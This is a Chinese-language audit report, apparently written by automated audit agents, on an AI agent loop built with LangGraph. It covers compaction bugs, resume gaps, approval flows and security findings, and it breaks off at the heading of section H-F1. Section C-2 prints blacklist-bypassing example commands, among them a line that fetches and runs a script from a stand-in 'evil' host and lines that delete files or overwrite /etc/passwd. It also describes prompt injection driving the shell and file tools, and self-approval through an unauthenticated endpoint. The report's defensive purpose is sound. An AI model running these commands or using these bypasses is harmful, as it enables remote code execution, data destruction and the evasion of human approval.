# WordLight Agent — Agent Loop 能力审计报告

> **日期**: 2026-09-12
> **目标**: /Users/solarest/project/yanyun-agent（审计范围限定为 Agent Loop 相关能力：LangGraph 主循环、上下文压缩、工具执行、事件/SSE、子 Agent 编排、断点续跑）
> **技术栈**: 后端 Python 3.12 + FastAPI + LangGraph + LangChain + Pydantic v2 + SQLAlchemy2/aiosqlite；前端 React 18 + TypeScript + Vite
> **模式**: full（5 个维度 finder agent + 6 个对抗性验证 agent，全部完成，无失败维度）
> **审计范围规模**: 约 6.4K LOC（后端 agent loop）+ 前端 SSE 链路 8 个文件
> **依赖审计**: `依赖审计降级跳过: pip-audit`（两次尝试均失败：pip-audit 创建解析用临时 venv 时 `ensurepip` 以 SIGABRT 终止；本机无法完成依赖漏洞扫描，**本报告不含任何依赖 CVE 结论**）
> **上次审计**: none（首次审计，全部发现记为 `new`）

---

## Summary

| 等级 | 数量 | 已验证 | 关键区域 |
|------|------|--------|----------|
| Critical | 2 | 2 | 上下文压缩摘要被静默删除；shell 工具构成未鉴权远程代码执行面 |
| High / P1 | 19 | 19 | AgentState 分组访问器覆盖写回、断点续跑链路断裂、事件序号与目录注册、审批链路、分层违规 |
| Medium / P2 | 79 | 20（其余 59 条标注 unverified） | 前后端事件契约漂移、配置项空转、重复定义与死代码、上帝对象、文档/spec 与实现不符 |
| 被验证推翻 | 4 | — | 见附录 |
| **合计入库** | **100** | 41 | 台账 `.audit/findings.json` |

**审计覆盖说明**：5 个 finder 维度全部完成（前后端契约、数据完整性、错误处理与安全、架构与代码质量、配置与持久化），无维度失败。所有 Critical/High 发现均经过对抗性验证；Medium 发现除 20 条由验证过程确认（多为从 high 降级而来，标记 `verified`）外，其余 59 条标记 `unverified`。

**验证带来的等级调整**：
- 升级 1 条：`shell 任意命令执行` high → **critical**（验证发现三条加重证据，见 C-2）
- 降级 21 条：原 critical/high 经核实影响面小于指控 → 5 条降为 High（C-1、H-A1、H-B1、H-B2、H-B3），16 条降为 Medium（M-1/2、M-1/3、M-2/23、M-4/30、M-5/34、M-5/35、M-5/36、M-6/53、M-6/56、M-6/57、M-7/59、M-7/60、M-7/61、M-7/64、M-7/74、M-7/77）。每条降级理由记录在该条的 `验证结论` 中。
- 推翻 4 条：见附录
- 验证过程新增 3 条原指控未包含的发现：M-2/24（`truncate_history` 静默返回空）、M-6/58（`teams.py` 未鉴权任意目录列举）、以及 C-2 的三条加重证据

---

## Delta vs Previous Audit

首次审计，无历史台账可比对。本次全部 98 条发现记为 `new`，台账已写入 `.audit/findings.json`。

> 建议：`.audit/` 当前未被 `.gitignore` 覆盖（已核实 `.gitignore` 无 audit/report 相关条目）。请自行添加 `.audit/` 与 `audit-report-*.md` 到 `.gitignore`（审计流程不代改 `.gitignore`）。

---

## Critical（立即修复）

### C-1 压缩摘要消息被 `add_messages` 静默删除：压缩后既丢旧消息也丢摘要

- **位置**: `backend/src/infrastructure/agent/nodes/compaction/compact_utils.py:107-129`
- **验证状态**: ✅ confirmed（验证 agent 在项目 venv 内用真实 langgraph reducer 复现）

**事实**：`compact_utils.py:107-119` 取 `to_compact` 首条消息的 id 作为 `first_id`，注入 `HumanMessage(content="[Context Summary]\n...", id=first_id)`；紧接着 `:126-129` 对 `to_compact` 中**每一条**消息（含 `first_id` 本身）生成 `RemoveMessage(id=msg_id)`。该列表经 `compaction/strategy.py:44-51 to_state_update()` 写入 `messages`，由 `agent_state.py:17` 的 `add_messages` 合并。

已安装的 langgraph 源码 `.venv/.../langgraph/graph/message.py:219-234` 的实际行为：摘要消息先按 id 进入 `merged_by_id` 并 `ids_to_remove.discard(id)`（:224-225），随后同 id 的 `RemoveMessage` 又 `ids_to_remove.add(id)`（:221-222），最终过滤 `merged = [m for m in merged if m.id not in ids_to_remove]`（:234）把摘要删除。验证 agent 实测：`left=[sys,a,b,c] + right=[sys, HumanMessage(id='a'), RemoveMessage(a), RemoveMessage(b), c]` → 输出仅 `[SystemMessage, c]`，摘要消失。

**影响（推论，置信度高）**：净效果比原指控更严重——摘要既替换又被删除，被压缩区间的全部内容**零替代地丢失**。且遥测 `compact_utils.py:140-142` 把摘要计入 `after_count`/`token_estimate`，节点对外报告"摘要成功"，而状态里根本没有摘要。受影响路径：`micro_compact.py:59-66` 与 `emergency_compact.py:66-73`（`soft_prune`/`skip` 不注入摘要，不受影响）。与 H-A4 叠加后，压缩结果可能是 `SystemMessage → 孤儿 ToolMessage`，即完全无补偿上下文。

**修复建议（假设：摘要应作为独立上下文条目存活）**：给摘要 `HumanMessage` 分配全新 id（或 `id=None`）并将其置于所有 `RemoveMessage` 之后；或从 `RemoveMessage` 循环中排除 `first_id`。补一条断言测试：`apply()` 后经 `add_messages` 合并，`messages` 中必须存在 `content` 以 `[Context Summary]` 开头的消息。

---

### C-2 shell 工具构成未鉴权远程代码执行面（三重加重）

- **位置**: `backend/src/infrastructure/tools/builtin/shell.py:70-75`
- **验证状态**: ✅ confirmed，**由 high 升级为 critical**

**事实**：
1. `shell.py:70-75` 用 `asyncio.create_subprocess_shell(command, ..., cwd=cwd)` 执行 LLM 逐字提供的命令；`cwd` 来自 LLM 工具参数 `working_dir`（`shell.py:28,48-53`），唯一校验是 `os.path.isdir(cwd)`（:56），**从不与 `context.workspace` 比较**。
2. `sandboxed=True`（`shell.py:24`）是装饰性的：`register/middleware/sandbox.py:18-23` 先执行 handler，之后才写 `result.metadata["sandboxed"] = True`，无 chroot/seccomp/namespace/降权/环境清洗。`SecurityMiddleware` 只对 `category == "file"` 生效（`security.py:29`），而 shell 是 `category="system"`。
3. 唯一真实闸门是 `ConfirmationMiddleware`，且是**可绕过的正则黑名单**（`confirmation/dangerous_commands.json` 仅 8 条规则；`classifier.py:40-48` 首次命中即返回）。无需确认即可绕过的例子：`find / -name '*.log' -delete`、`tee /etc/passwd`、`python3 -c "import shutil; shutil.rmtree(...)"`、`rm --recursive`（`-[a-zA-Z]*r` 不匹配 `--recursive`）、`curl evil/x.sh -o /tmp/x && bash /tmp/x`（规则要求字面管道符）。

**验证发现的三条加重证据（原指控未包含）**：
- `infrastructure/tools/builtin/team_tools.py:258` 构造 `ToolRegistry()` **不传 pipeline**，`register/registry.py:33` 退化为零中间件的 `ExecutionPipeline()`，而 `shell` 不在排除清单中 → **团队成员执行 shell 时完全没有确认与安全中间件**。
- `presentation/routes/tasks.py:199-204` 的 `/approvals` 端点无任何鉴权依赖，只校验 `toolCallId` 匹配 → 远程客户端可以自行批准自己触发的危险命令，人在环路控制形同虚设。
- `bootstrap.sh:145,152` 以 `--host 0.0.0.0 --port 8000` 启动 uvicorn，且 `presentation/dependencies.py` 全文无任何鉴权依赖 → **攻击面是局域网而非仅本机桌面**。

**影响（推论，置信度高）**：结合 LLM 可控的命令文本与间接提示注入（工具输出/网页内容直接进入上下文，见 M-76），这实质上等价于开发者机器上的未鉴权远程代码执行。

**修复建议（假设：项目仍需保留 shell 能力）**：
1. 把危险命令闸门从黑名单改为**白名单 + 默认要求确认**；
2. `working_dir` 强制约束在 `workspace` 内（`realpath` + `commonpath`）；
3. `team_tools.py:258` 传入 `build_default_pipeline()`，禁止零中间件注册表；
4. `/approvals` 与全部路由加统一鉴权依赖；
5. `SandboxMiddleware` 实现真实隔离或移除误导性的 `sandboxed` 标记；
6. `bootstrap.sh` 默认绑定 `127.0.0.1`，对外暴露需显式开关。

---

## High / P1（本周修复）

### 【A】AgentState 状态管理与上下文压缩

#### H-A1 `max_turns` 每轮被重置为默认 100，轮次预算护栏失效
- **位置**: `backend/src/infrastructure/agent/nodes/llm_call_node.py:79-84, 238-243` + `backend/src/domain/aggregates/agent/state_groups.py:28, 43-50`
- **验证状态**: ✅ confirmed（原 critical → **降级 high**）
- **事实**: `ControlFields.max_turns` 默认 100（`state_groups.py:28`），`to_update()` 无条件输出 `"max_turns"`（:46），无 None 哨兵跳过机制；`llm_call_node` 两个调用点构造 `ControlFields` 时均未传 `max_turns`。验证 agent 用 `StateGraph(AgentState)` 实测：初始 50 → 一次节点更新后变为 100。真实初值来自 `agent_loop_context.py:348-354`（子 Agent/团队成员为 50：`session_spawn.py:197-198`、`team_tools.py:242-243`；API 可传自定义值，`team/dto.py:28` 上限 500）。
- **影响（置信度高）**: 主 Agent 默认路径（100）恰好无感，因此降级；但子 Agent 预算被静默翻倍（50→100），用户/团队自定义预算（如 5）被改写为 100。消费方 `base_node.py:150` 与 `llm_call_node.py:221` 读取被篡改的值。
- **修复**: `ControlFields.to_update()` 只输出显式设置的字段（None 哨兵），或调用方先 `ControlFields.from_state(state)` 再改字段。补测试：`max_turns=3` 跑 5 轮，断言第 4 轮触发 `TURN_BUDGET_EXHAUSTED`。

#### H-A2 `ContextFields` 部分构造覆盖写回，重置上下文窗口与压缩计数
- **位置**: `backend/src/infrastructure/agent/nodes/llm_call_node.py:246-253` + `state_groups.py:57-63, 77-86`
- **验证状态**: ✅ confirmed
- **事实**: `ContextFields` 默认 `max_tokens=128_000`、`compaction_attempts=0`、`last_strategy=None`；`to_update()` 无条件输出 `max_context_tokens`/`context_compaction_attempts`/`emergency_compact_requested`/`last_context_strategy`。`llm_call_node.py:246-253` 只传 `baseline`/`baseline_count`/`estimate`。实测：种子值 `1_000_000 / 2 / True / 'micro_compact'` → 更新后 `128000 / 0 / False / None`。
- **可达性核实（验证 agent 补充）**: 该分支仅在 `prompt_tokens is not None` 时执行；`langchain_openai` 仅在**未设置 base_url** 时启用 `stream_usage`（`.venv/.../langchain_openai/chat_models/base.py:1144-1163`），而 `openai_provider.py:108-142` 总是传 base_url → OpenAI 兼容 provider 可能拿不到 usage；但 `ChatAnthropic` 流式总是填充 `usage_metadata`（`.venv/.../langchain_anthropic/chat_models.py:1602-1618`）→ **1M 窗口的 Claude 模型上该 bug 是活的**。
- **影响（置信度高）**: 大窗口模型第一轮后水位线按 128k 计算（`micro_compact.py:48` 的 0.6 水线、`soft_prune.py:51` 的 0.4 水线），压缩被无谓提前触发。
- **附带风险**: 同一覆盖写回偶然把 `context_compaction_attempts` 归零，掩盖了 H-D4（附录）描述的"计数永不复位"潜在缺陷。**修 H-A2 时必须同时加显式的成功复位**，否则该潜在缺陷会转为真实缺陷。
- **修复**: `ContextFields.to_update()` 只写显式字段，或先 `from_state` 再局部更新。

#### H-A3 clarify/task_create 优先级过滤产生永不配对的 tool_call_id
- **位置**: `backend/src/infrastructure/agent/nodes/tool_execute_node.py:247-268, 366-383` + `llm_call_node.py:229-232`
- **验证状态**: ✅ confirmed
- **事实**: `llm_call_node.py:229-231` 写入的 `AIMessage.tool_calls` 保留全部原始调用，之后无任何重写/裁剪；`tool_execute_node` 把 `pending_tools` 过滤为仅 clarify 或仅 task_create，被过滤掉的调用从此消失；`:377` 是全后端唯一的 `ToolMessage` 构造点，只为队首生成响应；`:383` 写回 `pending_tools[1:]`。无任何孤儿/配对修复逻辑（grep `orphan|pair|配对` 无命中）。
- **影响范围修正（验证 agent）**: clarify 路径**不会**触发（`clarify.py:49` 设 `awaiting_user_input` → `agent_routing.py:60-61` 返回 END，本轮无第二次 LLM 调用；跨任务回放 `conversation_assembly.py:36-51` 剥离 tool_calls）。**可复现的破坏是 task_create 路径**：`task_create.py:104-112` 不设 `awaiting_user_input` → 回到 `context_compact → llm_call`，AIMessage 上多余的 tool_call id 无 ToolMessage → provider 400 拒绝请求。
- **修复**: 过滤时不丢弃而是"取消"——为每个被过滤的 tool_call 合成 ToolMessage（如 `skipped: superseded by clarify`，保留原 id），或同步重写 AIMessage.tool_calls 为实际执行子集。

#### H-A4 压缩切片无 tool_call/tool_result 配对保护，可留下孤儿 ToolMessage
- **位置**: `backend/src/infrastructure/agent/nodes/compaction/compact_utils.py:82-83, 126-138`
- **验证状态**: ✅ confirmed
- **事实**: `compact_end = -keep_recent`（固定索引），`to_compact = messages[preserve_start:compact_end]`，`:138` 无条件保留尾部 `keep_recent` 条；整个 compaction 包内无任何 `tool_calls` 检查（grep 仅命中 `soft_prune.py:99-101` 的内容截断）。对比：`prompt_context_impl.py:144-189` 的历史裁剪**明确**以 `tool_call_round` 为原子单位——说明项目知道该约束，只是没在压缩侧应用。`keep_recent` 常量：`micro_compact.py:27=10`、`emergency_compact.py:26=3`。
- **影响（置信度高）**: 切点落在 `AIMessage(tool_calls)` 与其 ToolMessage 之间时，保留尾部以孤儿 ToolMessage 开头 → 下一次 `llm_call_node.py:93` 的 `astream` 被 provider 拒绝；该错误不含上下文超限标记，故 `context_limit.py:19 can_handle` 返回 False，落到 default_handler 直接终止任务。与 C-1 叠加时压缩结果可能完全没有补偿消息。
- **修复**: 对切点做配对修正（向前扩展 `to_compact` 或向后收缩尾部，使尾部首条不是 ToolMessage），复用 `group_messages` 的分组思路。补测试：压缩后不存在没有前置 AIMessage 的 ToolMessage。

#### H-A5 `thinking_text` 每轮覆盖而非累积，早期思考内容不可恢复
- **位置**: `backend/src/infrastructure/agent/nodes/llm_call_node.py:103, 204, 235` + `backend/src/application/services/task_completion_service.py:161, 317-318` + `frontend/src/application/services/useChat.ts:465`
- **验证状态**: ✅ confirmed（原 critical → **降级 high**）
- **事实**: `AgentState` 只有 `messages` 带 reducer（`agent_state.py:17`），`thinking_text`（:49）是普通 LastValue channel → 后写覆盖。`llm_call_node.py:103` 每轮重置本地累加器，`:235` 只写本轮值；`:204` 事件载荷同样是单轮值。持久化 `task_completion_service.py:161` → `:191-192` 存为 `thinking_content`；`_build_segments:317-318` 从该单一字符串生成**一个** thinking segment，而其自身注释 `:316` 声称"所有回合的思考内容"（意图与行为不符）。前端 `useChat.ts:350-363` 累积 `thinking:chunk`，随后 `:465` `data.thinkingText || msg.thinking_content` 每次 `llm:complete` 用本轮值覆盖累积值；`MessageBubble.tsx:158/310` 渲染该字段 → 实时与刷新后都可见丢失。若末轮无 reasoning_content，`thinking_text` 变为空串，连早前轮次的持久化思考也被抹掉。
- **降级理由（验证结论）**: 真实的静默数据丢失，但仅限于 reasoning trace/可观测性字段，不影响控制流、工具配对或 provider 正确性；实时 SSE segments 在内存中仍保留每轮 thinking 块。
- **修复**: 写回时用累积值或给 `thinking_text` 加累加 reducer；`llm:complete` 改发 `thinkingDelta`；前端改为 `msg.thinking_content || data.thinkingText`。

---

### 【B】断点续跑、事件持久化与重放

#### H-B1 不存在重启/重连恢复入口，崩溃中断的 RUNNING 任务永不恢复
- **位置**: `backend/src/application/services/agent_loop_runner.py:190-249` + `backend/src/presentation/routes/tasks.py:246-253`
- **验证状态**: ✅ confirmed（原 critical → **降级 high**）
- **事实**: `create_app()`（`presentation/app.py:71-121`）只注册路由、重置图缓存、`init_db()`、构建 `StreamEventService`——**无 lifespan/on_event 钩子、无任务扫描**。`resume_from_snapshot` 全仓只有一个生产调用方：`tasks.py:246-253` 的 `/approvals`，而该端点在无 `pending_confirmation` 时 404（:232-243）。`SQLiteTaskRepository.get_active_by_session_id`（`sqlite_task_repo.py:84-99`）定义了但零调用方。`resume_from_snapshot` 在 `pending` 为 None 且 `approval=None` 时**可以走通**（:206-210 守卫是 `if pending and ...`），能力存在但从未被这样调用。
- **降级理由（验证结论）**: 属设计缺口而非严格意义的代码 bug——`docs/superpowers/specs/2026-08-31-local-agent-state-recovery-design.md:33,38` 明确要求重启后恢复 RUNNING 任务，`README.md:20,27` 宣传"任务本地状态恢复"已实现，但接线从未落地（`openspec/changes/session-process-state-to-files/tasks.md` 5.4/9.2/15.2 仍未勾选）。部分缓解：`sse_stream.py:25-26` 刻意禁止 SSE 触发恢复；`management.py:115-133` 允许用户手动取消孤儿 RUNNING 任务，故任务不会不可逆卡死。
- **修复**: 增加 lifespan 启动扫描（遍历 RUNNING/PAUSED 任务，读最新可用快照，`resume_from_snapshot(approval=None)`）；无可用快照时把孤儿 RUNNING 标记 FAILED，让前端停止显示为活跃。

#### H-B2 任务取消/失败时用户消息永久丢失
- **位置**: `backend/src/application/agent_loop/send_message.py:166-174` + `backend/src/application/services/task_completion_service.py:173-184` + `backend/src/application/services/agent_loop_lifecycle.py:70-122`
- **验证状态**: ✅ confirmed（原 critical → **降级 high**）
- **事实**: 启用 file_storage 时用户消息只写 `user_msg.json`（DB 分支是 `else`，:174）。提升到 `session_messages` 只发生在 `finalize()` 内；`handle_cancellation`/`handle_failure` 只更新任务状态与发事件，都不调用 finalize；`read_user_msg` 只有一个调用方（`task_completion_service.py:174`）。`HistoryLoader` 只读 DB（`history_loader.py:133-146`），`sessions.py:139` 也用同一 repo 服务 UI → 取消/崩溃后该用户轮次从历史与重载 UI 中双双消失。可达路径：`tasks.py:170-188` → `management.py:110 asyncio_task.cancel()` → `runner.py:177 CancelledError`。
- **降级理由（验证结论）**: 整轮（用户 + 部分助手）一致地丢失而非数据损坏；且失败分支比指控罕见得多——`base_node.py:90-94` 把节点异常转成 `{error, should_end}` 状态更新，多数错误仍能走到 `finalize()`。真正绕过的是取消分支与建图前失败。`tasks.md:29` 的"取消后用户消息仍在 DB"集成测试未写。
- **修复**: 在 `handle_failure`/`handle_cancellation` 中也提升 `user_msg.json`；或同步落库用户行、只延迟助手行。补该集成测试。

#### H-B3 事件序号仅存内存且重启归零，重放与实时流双双静默丢弃新事件
- **位置**: `backend/src/application/agent_loop/stream_event.py:33, 97-99` + `backend/src/application/services/session_file_storage.py:78`
- **验证状态**: ✅ confirmed（原 critical → **降级 high**，但机制比指控更强）
- **事实**: `_sequences` 是纯进程内存 `defaultdict(int)`；`emit()` 递增并把该 seq 落盘；`set_task_dir`（:38-40）只存 Path，从不读 `events.jsonl`；grep 确认无任何 high-water mark 初始化或持久化。`session_file_storage.py:78` 丢弃所有 `seq <= last_event_id` 的事件。
- **验证补充的两条具体丢弃路径**: (a) 重启后带 Last-Event-ID 重连 → `stream_event.py:237` 过滤掉旧事件与重启后的新事件；(b) 不带 Last-Event-ID 重连 → `get_all_events`（:208）重放重复 seq 区间，`sse_stream.py:57-59` 把 `max_replayed_seq` 设为旧最大值，`sse_stream.py:70` 随后压制所有 seq ≤ 该值的实时事件。此外线上会发出重复 `id:`，违反 SSE 单调性（浏览器自身 lastEventId 追踪也受影响）。
- **修复**: `set_task_dir` 时从 `events.jsonl` 已有最大 seq 续号（或在 `meta.json` 持久化 high-water mark）；或改用跨重启稳定的单调 ID（ULID/时间戳）。

#### H-B4 审批恢复只执行队首工具，剩余 pending_tool_calls 被丢弃
- **位置**: `backend/src/application/services/agent_loop_runner.py:229-236` + `backend/src/infrastructure/agent/workflow_builder.py:45, 59`
- **验证状态**: ✅ confirmed
- **事实**: `tool_execute_node.py:383` 返回 `pending_tools[1:]`（只执行队首，:270-279）；`agent_loop_runner.py:229` 在图外只调用一次 `tool_execute_node`，随后 `:236 graph.ainvoke(state)`。入口是 `context_compact → llm_call`（`workflow_builder.py:45,59`），路由由 `route_after_llm` 依据**新** AIMessage 的 tool_calls 决定；`llm_call_node.py:232` 用新模型的调用覆盖 `pending_tool_calls`。无任何边或循环重新排空剩余队列（`route_after_tool_execute` 只在新一次 tool_execute 后可达）。无孤儿清理逻辑 → AIMessage 保留 N 个 tool_calls 而只有 1 个 ToolMessage。
- **指控细节修正（验证结论）**: 原指控称"直接 END"不准确——因为入口总是先调 LLM，`messages[-1]` 是新 AIMessage 而非 ToolMessage。但结论成立且更糟：旧 pending 调用被覆盖丢失，且上一条 AIMessage 上未响应的 tool_call id 会在下一次 `llm_call` 触发 provider 400。
- **修复**: 恢复时先循环排空 `pending_tool_calls` 再进图；或加显式 resume 入口节点（`Command(goto="tool_execute")`）；或让 `route_after_llm` 回退检查 `state["pending_tool_calls"]`。

#### H-B5 `resume_from_snapshot` 无异常处理 + 路由裸 `create_task`，失败后任务永久 RUNNING
- **位置**: `backend/src/application/services/agent_loop_runner.py:190-249` + `backend/src/presentation/routes/tasks.py:246-253`
- **验证状态**: ✅ confirmed
- **事实**: `resume_from_snapshot` 全程无 try/except：`deserialize_agent_state`（:205）、`build_all`（:212）、`tool_execute_node`（:229）、`graph.ainvoke`（:236）均裸调用。对比 `run()` 有 `except asyncio.CancelledError → handle_cancellation`（:177-181）与 `except Exception → handle_failure`（:183-188）。`tasks.py:246-253` 用裸 `asyncio.create_task`，句柄未保存、无 `add_done_callback`、不 await——对比 `send_message.py:222-228` 注册了任务与两个回调。因 `handle_awaiting_confirmation`（:64-68）已置 `TaskStatus.RUNNING`，被吞掉的异常使任务永久 RUNNING 且不发 TASK_FAILED。真实可抛来源：`build_all` 可抛 `LLM Provider is not configured`（`agent_loop_context.py:243-244`）；`persist_state_node.py:19-27` 是普通函数（非 BaseNode），写快照错误会逃逸 `ainvoke`。
- **缓解（验证结论）**: asyncio 在 GC 时会记 "Task exception was never retrieved"，日志非完全静默；`management.py:108-133` 因 `running_tasks` 不持有该句柄而落到手动 CANCELLED 转换，用户不会永久卡死。
- **修复**: 复用 `run()` 的 lifecycle try/except；把 asyncio.Task 注册进 `app.state.running_tasks` 并加 done callback。

#### H-B6 `StreamEventService._task_dirs` 内存态：resume 与 team 链路从不注册 → 事件不落盘、重放为空
- **位置**: `backend/src/application/agent_loop/stream_event.py:31-33, 53-56, 204-206, 232-234`
- **验证状态**: ✅ confirmed（**影响面比指控更广**）
- **事实**: `_task_dirs`/`_sequences` 仅内存；`_save_event` 在 `task_dir is None` 时 return（:53-56），`_save_events` 同理（:65-72），`get_all_events`/`get_events_after` 返回 `[]`（:204-206, :232-234）。穷举 grep：`set_task_dir` 全仓唯一生产调用方是 `send_message.py:154-155`。无任何懒推导兜底——通过 `configurable['task_dir']` 传入图的目录从未桥接给 `StreamEventService`。`resume_from_snapshot`（:190-249）收到 `task_dir` 却从不注册。`remove_task_dir` 零调用方。
- **验证补充（原指控未包含）**: `application/team/execution.py:196-213` 调用 `loop_runner.run(...)` **不传 task_dir**（团队 leader），`infrastructure/tools/builtin/team_tools.py`（~:230）对成员同样如此 → **团队模式任务每次运行都不持久化事件与快照，无需重启即触发**；因此团队任务的 `/approvals` 永远无法工作。前端明确依赖重放（`useChat.ts:644` 注释"后端会自动回放所有事件"，:645-655）。无启动钩子重新注册目录。
- **修复**: 在 `StreamEventService` 内按 `base_path/<session_id>/<task_id>` 懒推导 task_dir；`resume_from_snapshot` 开头调用 `set_task_dir`；团队链路统一经 `SendMessageUseCase` 或显式创建 task_dir；`task_dir` 缺失时记 warning 而非静默 return；在终态生命周期调用 `remove_task_dir`。

---

### 【C】审批与子 Agent 确认链路

#### H-C1 子 Agent 的危险命令确认永远返回 404，前端确认卡是死胡同
- **位置**: `backend/src/presentation/routes/tasks.py:230-243` + `backend/src/application/services/session_file_storage.py:128-152`
- **验证状态**: ✅ confirmed
- **事实**: 端点计算 `task_dir = base_path / task.session_id / task.id` 并只读该目录最新快照。子 Agent 快照在别处：`send_message.py:147-150` → `create_sub_agent_dir` → `<base>/<session>/<parent_task_id>/sub_agents/<sub_task_id>/`（`session_file_storage.py:141-152`）；`read_latest_checkpoint`（:128-137）只 glob `task_dir/checkpoints/turn_*.json`，全仓无递归扫描 `sub_agents` 的逻辑。待确认项登记与广播都用**父** id：`confirmation.py:72-74` `effective_task_id = extra.get('parent_task_id') or context.task_id`，用于 :91 注册与 :95-99 发事件。前端因此对父 id 提交（`MessageBubble.tsx:289`、`MessageTimeline.tsx:154`），而父任务自身工具是 `session_spawn`，从不返回 `CONFIRMATION_METADATA_KEY`（`tool_execute_node.py:281-304`）→ 父快照 `pending_confirmation=None` → 404 `NO_PENDING_APPROVAL`（:234-243）。即使前端传 sub_task_id，`base/session/<sub_task_id>` 不存在 → 同样 404。
- **放大器（验证结论）**: `MessageTimeline.tsx:154-156` 提交审批后不 await/不检查响应即标记 `confirmSubmitted` → **UI 报告成功而后端 404**；同时 `session_spawn` 阻塞在子 Agent 上并在 :237-253 超时。
- **修复**: 审批解析递归扫描 `task_dir/sub_agents/*/checkpoints`，或在登记待审批时把快照路径记入 `PendingApprovalRegistry`，使 `tool_call_id → 快照目录` 唯一可解析；前端检查审批响应。

#### H-C2 子 Agent 等待确认被误判为"执行超时 300s"
- **位置**: `backend/src/infrastructure/tools/builtin/session_spawn.py:239-253, 307-326`
- **验证状态**: ✅ confirmed
- **事实**: 子 Agent 继承父的完整注册表含 `ConfirmationMiddleware`（`sub_agent_runtime.py:71,97` → `dependencies.py:243` → `confirmation/pipeline.py:49`）。触发确认时 `agent_loop_runner.py:163-165` 调 `handle_awaiting_confirmation`，置 `status=RUNNING` 且**从不设 `completed_at`**（`agent_loop_lifecycle.py:64-68`）。`session_spawn.py:239-240` 等待的 runner 任务立即返回，`:250-253` 立刻抛 `TimeoutError('Sub-agent execution timeout after 300s')`；`:307-326` 转成 `ToolResult(success=False, output='Error: Failed to spawn sub-agent: Sub-agent execution timeout after 300s')` 喂给主 LLM。全仓无区分"等待确认"与"超时"的分支。
- **验证补充**: 该子任务真正不可恢复——其快照在 `<parent>/sub_agents/<sub_id>`，而 `/approvals` 查 `base_path/session_id/task_id` → 404（与 H-C1 同因），RUNNING 子任务永不能恢复。
- **修复**: 读 `completed_task` 后区分三态（FAILED / awaiting_confirmation / 真超时）；对确认等待态返回明确的 `awaiting_user_decision` 并把 `pending_confirmation` 冒泡到父 state。

---

### 【D】静默降级

#### H-D1 LLM 空响应被标记为"任务完成"，用户看到空白成功回复
- **位置**: `backend/src/infrastructure/agent/nodes/llm_call_node.py:221-222`
- **验证状态**: ✅ confirmed（原为 inferred，验证后转为 observed）
- **事实**: `should_end`/`is_complete` 仅由 `pending_tool_calls` 推导，无任何内容检查。零 chunk 时 `accumulated=None`（:162-165, 273-274）、`full_text=''`，无守卫。错误处理链无法覆盖：它只在 `except Exception` 块内被调用（:166-170），`context_limit`/`timeout`/`default_handler` 只处理抛出的异常，从不处理"成功但空"的响应。4 节点图无评估节点（`workflow_builder.py:39-42`）；grep 空响应/SYSTEM CORRECTION 无命中；`route_after_llm` 把无 tool_calls 直接送 END（`agent_routing.py:48-50`）。下游 `task_completion_service.py:154-158` 从空 AI 消息派生 `assistant_content`，`:186-207` 持久化 `SessionMessage(status=COMPLETED, content='')` + `TaskStatus.COMPLETED`。
- **历史核实（验证结论）**: 历史上的 empty_feedback/observe 节点已在工作流改造中移除（git 5909a7c）；`.qoder/specs/agent-workflow-optimization.md:181` 的"C1 空响应"是未实现计划 → 当前代码无既往防护存活。
- **修复**: 增加空响应校验（`accumulated is None` 或 `full_text.strip()==''` 且无 tool_calls → 设 error 并走错误处理链/有限重试），而非标记 `is_complete`。

---

### 【E】安全

#### H-E1 `workspace` 由请求体控制且无任何校验 → 任意文件读写
- **位置**: `backend/src/application/dtos/session_dto.py:29-30` + `backend/src/infrastructure/tools/builtin/file_ops.py:282-294`
- **验证状态**: ✅ confirmed
- **事实**: 全链路零校验：DTO 无 `min_length`/`pattern`/`field_validator`/白名单（`session_dto.py:29-30`）→ 路由 `sessions.py:273` 直接传 `dto.workspace or "/tmp/agent-workspace"`（该路由只做 Agent 存在性与 Session 归属检查）→ `send_message.py:130-140 Task(workspace=...)` → `agent_loop_runner.py:134` → `AgentState` → `tool_execute_node.py:216 workspace=state.get("workspace","")` → 边界 `file_ops.py:282-294 _resolve_path`：设置 workspace 时只要求 `commonpath([resolved, workspace_root]) == workspace_root`，**无根目录白名单**；`workspace="/"` 时 `commonpath` 对任意绝对路径都返回 `"/"` → `/etc`、`~/.ssh`、`~/Library` 全部可读写。更糟：`workspace=""` 时 `:289` 的 `if workspace:` 为假 → **完全无边界**。
- **声称的补偿控制不存在（验证结论）**: `register/middleware/security.py:29-32` 回退 `allowed_paths = [context.workspace]`——同一个请求可控值；且 `register/decorator.py:69-72` 从不填充 `ToolPolicy.allowed_paths`，故 `security.py:30` 恒为空，该中间件对路径检查是**同义反复**。
- **可利用性**: `bootstrap.sh:145,152` 绑定 `0.0.0.0:8000` 且无鉴权依赖 → 局域网客户端可 POST `workspace="/"` 后经提示注入驱动 file_read/file_write。
- **修复**: 服务端强制把 workspace 限定在配置根目录（`AGENT_WORKSPACE_ROOT`）之下，`realpath` + `commonpath` 校验并拒绝符号链接逃逸；或由服务端按 session 分配目录、忽略客户端传入值；填充 `ToolPolicy.allowed_paths` 使 SecurityMiddleware 真正生效。

#### H-E2 SSE 与全部 API 端点无鉴权，会话内容可被任意订阅
- **位置**: `backend/src/presentation/routes/sse_stream.py:16-17` + `backend/src/presentation/app.py:71-97`
- **验证状态**: ✅ confirmed
- **事实**: `stream_events(task_id, request)` 无任何 `Depends(...)` 鉴权；`app.py:71-97` 只注册 CORSMiddleware（`allow_origins=["http://localhost:3000"]`）与路由，无鉴权中间件；`dependencies.py` 全文只有 repository/use-case 工厂，零鉴权或归属依赖。重放真实存在：`sse_stream.py:53 get_all_events(task_id)` 重放全部历史，而工具输出就在这些事件里（`tool_execute_node.py:104-115` 发 `TOOL_RESULT` 含 `output`）→ file_read 的文件内容与 shell stdout 被推给任意订阅者。所有兄弟端点同样无鉴权（agents/sessions/teams/memory/skills/llm_config）。
- **指控前提修正（验证结论）**: `task_id` **不可**靠猜测枚举——`domain/entities/base.py:18` 用 `str(uuid4())`（122 位熵）。但枚举不必要：id 由其他无鉴权端点免费泄露——`tasks.py:91-121 GET /api/tasks` 返回每个任务的 id/result/workspace，`sessions.py:151-179 GET .../active-tasks` 返回活跃 task_id。攻击者列出任务再逐个订阅即可。
- **可利用性**: 不限于本机桌面——绑定 `0.0.0.0`，CORS 只约束浏览器不约束 curl → 局域网是真实攻击面；与 H-E1/C-2 叠加，被诱导读取的任意文件会出现在流中。
- **修复**: 引入统一鉴权依赖（API Key/JWT）覆盖含 SSE 的全部路由，并校验 task 与调用者 session/agent 的归属；`GET /api/tasks` 一并修复。

---

### 【F】架构一致性

#### H-F1 应用层系统性直接 import 基础设施实现（19 处，指控的 18 处偏保守）
